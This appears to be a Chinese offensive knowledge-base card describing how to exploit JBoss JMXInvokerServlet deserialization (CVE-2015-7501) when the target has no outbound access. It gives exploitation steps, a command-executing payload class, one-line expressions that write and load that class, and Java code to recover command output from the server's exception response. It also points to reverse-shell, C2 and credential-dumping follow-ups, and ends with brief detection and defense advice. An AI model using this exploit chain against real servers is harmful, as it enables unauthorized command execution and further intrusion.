---
id: web-java-component-jboss-jmxinvoker-local-class-urlclassloader-exception-echo
title: JBoss JMXInvokerServlet 无远程类加载利用：落地 payload.class + URLClassLoader 加载 + 异常携带命令回显
type: scenario
domain: web
path: web/java/component
technique: jboss-jmxinvoker-local-classloader-exception-echo
tags:
- jboss
- java
- deserialization
- cve-2015-7501
- urlclassloader
- echo
- no-egress
cve:
- CVE-2015-7501
severity: critical
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V918
  verified_at: '2026-11-17T18:39:36+08:00'
  notes: 已对照 content.md 与 16 张图核对：JMXInvokerServlet/ReadOnlyAccessFilter 反序列化、FileOutputStream 落 payload.class、URLClassLoader(file:./) 加载实例化、payload 构造函数 throw Exception、响应 MarshalledValue→InvocationException 解包取回显（图02 net user 输出）均与原文一致；实测反打链（jexboss 扫描、CC-3.2.1 ReverseShell ser、nc/curl 反弹、CS 抓哈希、REG ADD 3389、EW lcx 转发出 RDP）为工具化同链已并入既有卡，不另建。修正：PoC 落盘文件名由 payload.class 改为 RunCheckConfig.class 使其与 loadClass 参数及源码类名一致（原文正文示例 payload/loadClass 与源码类名 RunCheckConfig 本身不一致），并补充文件名必须等于类名的说明。severity=critical 恰当，confidence=medium 恰当（原文未给完整 CC transformer 链）；affected_versions 未设（原文无受影响区间，jboss-4.0.5.GA 仅为目标环境）；frontmatter 无 sources/source_url。未验证点：CC 链未拼装复跑。
url: /docs/web/java/component/web-java-component-jboss-jmxinvoker-local-class-urlclassloader-exception-echo/
draft: false
kb_aliases:
- JBoss 反序列化不出网利用
- URLClassLoader file:./ 加载
- 异常回显 MarshalledValue
- FileOutputStream 落地 class
---

## 一句话结论

JBoss `/invoker/JMXInvokerServlet` 反序列化环境无法加载远程类、也无法直接带外时，可用 CommonsCollections 之类可调任意方法的 gadget 链执行两条“一行式”表达式：先用 `FileOutputStream("./payload.class")` 把编译好的恶意类写入 JBoss 当前目录，再用 `URLClassLoader` 以 `file:./` 加载并实例化该类；该类构造函数执行命令后把输出塞进 Exception 抛出，异常随 `MarshalledValue`/`InvocationException` 由 HTTP 响应返回，本地解包即可拿到命令回显。

## 原理

- JMXInvokerServlet 只反序列化一次请求对象，常规 CC 链构造的代码执行是“单表达式链式调用”，不能带分号和多条语句；命令输出也没有直接回显通道。
- 第一个表达式利用 gadget 链调用 `new FileOutputStream("./payload.class").write(new byte[]{...})`，把本地编译好的 class 字节码落到 JBoss 进程当前工作目录（相对路径 `.` 无需知道绝对路径）；如需任意目录可改为绝对或相对路径。
- 第二个表达式利用 gadget 链调用 `java.net.URLClassLoader.getConstructor(URL[].class).newInstance(new URL[]{new URL("file:./")}).loadClass("payload").newInstance("cmd.exe /c whoami")`，在目标 JVM 内从当前目录加载并实例化 payload 类，不依赖外网。
- payload 类构造函数用 `Runtime.getRuntime().exec(args)` 执行命令，读取 stdout 拼成字符串，然后 `throw new Exception(result)`；异常对象会随 JMX 调用失败一起返回。
- JMXInvokerServlet 的返回值是 `MarshalledValue`；执行异常时内部封装 `InvocationException`。客户端把响应体按 HTTP 头结束标志 `\r\n\r\n` 切出序列化流，`ObjectInputStream.readObject()` 得到 `MarshalledValue`，再逐层 `getTargetException().getCause()...getMessage()` 取出携带命令输出的异常消息。
- 成立前提是目标 classpath 有可调用任意方法的 gadget（如 CommonsCollections 3.2.1）、JBoss 进程对当前目录可写、且未启用反序列化类白名单。

## 触发条件

- JBoss AS 的 `/invoker/JMXInvokerServlet` 可未授权访问并反序列化请求体（CVE-2015-7501 系）。
- classpath 存在 CommonsCollections 等可构造任意方法调用链的依赖。
- JBoss 进程当前工作目录可写，或已知可写路径。
- 目标不允许/不能加载远程类，但允许从 `file:` URL 加载本地类；无 ObjectInputFilter/JEP290 类白名单拦截 URLClassLoader 与 FileOutputStream。

## 利用步骤

1. 本地编写 payload 类（类名与后续 `loadClass` 参数一致），构造函数执行命令并把输出作为 Exception message 抛出，编译得到 `payload.class`，提取字节数组。
2. 构造第一条 CC 链，调用 `new FileOutputStream("./payload.class").write(bytes)`，发送到 `/invoker/JMXInvokerServlet`，把 class 落到目标当前目录。
3. 构造第二条 CC 链，调用 URLClassLoader 构造器加载 `file:./` 下的 `payload` 类并以命令参数实例化。
4. 保存 HTTP 响应体为 `response.bin`，定位 `\r\n\r\n` 之后的 Java 序列化数据。
5. 用 `ObjectInputStream` 反序列化为 `MarshalledValue`，取 `InvocationException` 并逐层取 cause，打印异常 message 即命令输出。
6. 将命令替换为 `net user`、`whoami`、`ipconfig` 等验证；需要稳定交互时改为反弹 shell 或 C2。

## PoC

payload 类（最小化）：

```java
public class RunCheckConfig {
    public RunCheckConfig(String args) throws Exception {
        Process proc = Runtime.getRuntime().exec(args);
        BufferedReader br = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        StringBuffer sb = new StringBuffer();
        String line;
        while ((line = br.readLine()) != null) sb.append(line).append("\n");
        throw new Exception(sb.toString());
    }
}
```

两条一行式表达式：

```text
new FileOutputStream("./RunCheckConfig.class").write(new byte[]{0xCA,0xFE,0xBA,0xBE,...})
java.net.URLClassLoader.getConstructor(java.net.URL[].class)
  .newInstance(new java.net.URL[]{new java.net.URL("file:./")})
  .loadClass("RunCheckConfig").newInstance("cmd.exe /c net user")
```

注意常量与文件名必须严格对应：`URLClassLoader.loadClass("X")` 只会找 `X.class`，落盘文件名（如 `payload.class`）必须与类名一致；原文正文示例写的是 `payload.class`/`loadClass("payload")`，而给出的源码类名是 `RunCheckConfig`，实际使用时需统一为同一个名字。

回显解包（节选）：

```java
ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(classBytes));
MarshalledValue mv = (MarshalledValue) ois.readObject();
InvocationException e = (InvocationException) mv.get();
System.out.println(e.getTargetException().getCause().getCause().getCause().getMessage());
```

原文实测解包后输出 `net user` 的账户列表。说明：原文未给出完整的 CC transformer 链构造代码，需结合 KB 中 CommonsCollections 链自行拼装，故置信度 medium。

## 变体与关联

- 变体：payload 类可改为反弹 shell、下载 C2、内存马；也可用 `TemplatesImpl`、BCEL 等类加载原语替代 URLClassLoader。
- 关联：[[web-java-component-jboss-jexboss-jmxinvokerservlet-deserialization]]（同一端点的工具化利用）、[[web-java-component-jboss-cve-2017-12149-invoker-readonly-deserialization]]（同系列 HttpInvoker 端点）、[[web-java-classloader-urlclassloader-addurl-uploaded-jar-deser-rce]]（URLClassLoader 另一条 classpath 注入路径）、CommonsCollections gadget 卡。
- 边界：目标 JDK 禁止 `file:` URL 加载、当前目录不可写、存在反序列化类白名单时失效；异常回显依赖 JMXInvokerServlet 的 MarshalledValue 包装行为。

## 检测与防御

- 检测：`/invoker/JMXInvokerServlet` 收到 Java 序列化魔数 `AC ED 00 05` 的 POST；JBoss 工作目录出现陌生 `.class` 文件；JBoss 进程创建 cmd/powershell 子进程；响应体出现 Java 序列化数据与 InvocationException。
- 防御：移除或限制 `/invoker/*`；升级 JBoss；配置 ObjectInputFilter 类白名单；JBoss 进程低权限运行且工作目录不可写；部署 RASP/WAF 阻断序列化请求。
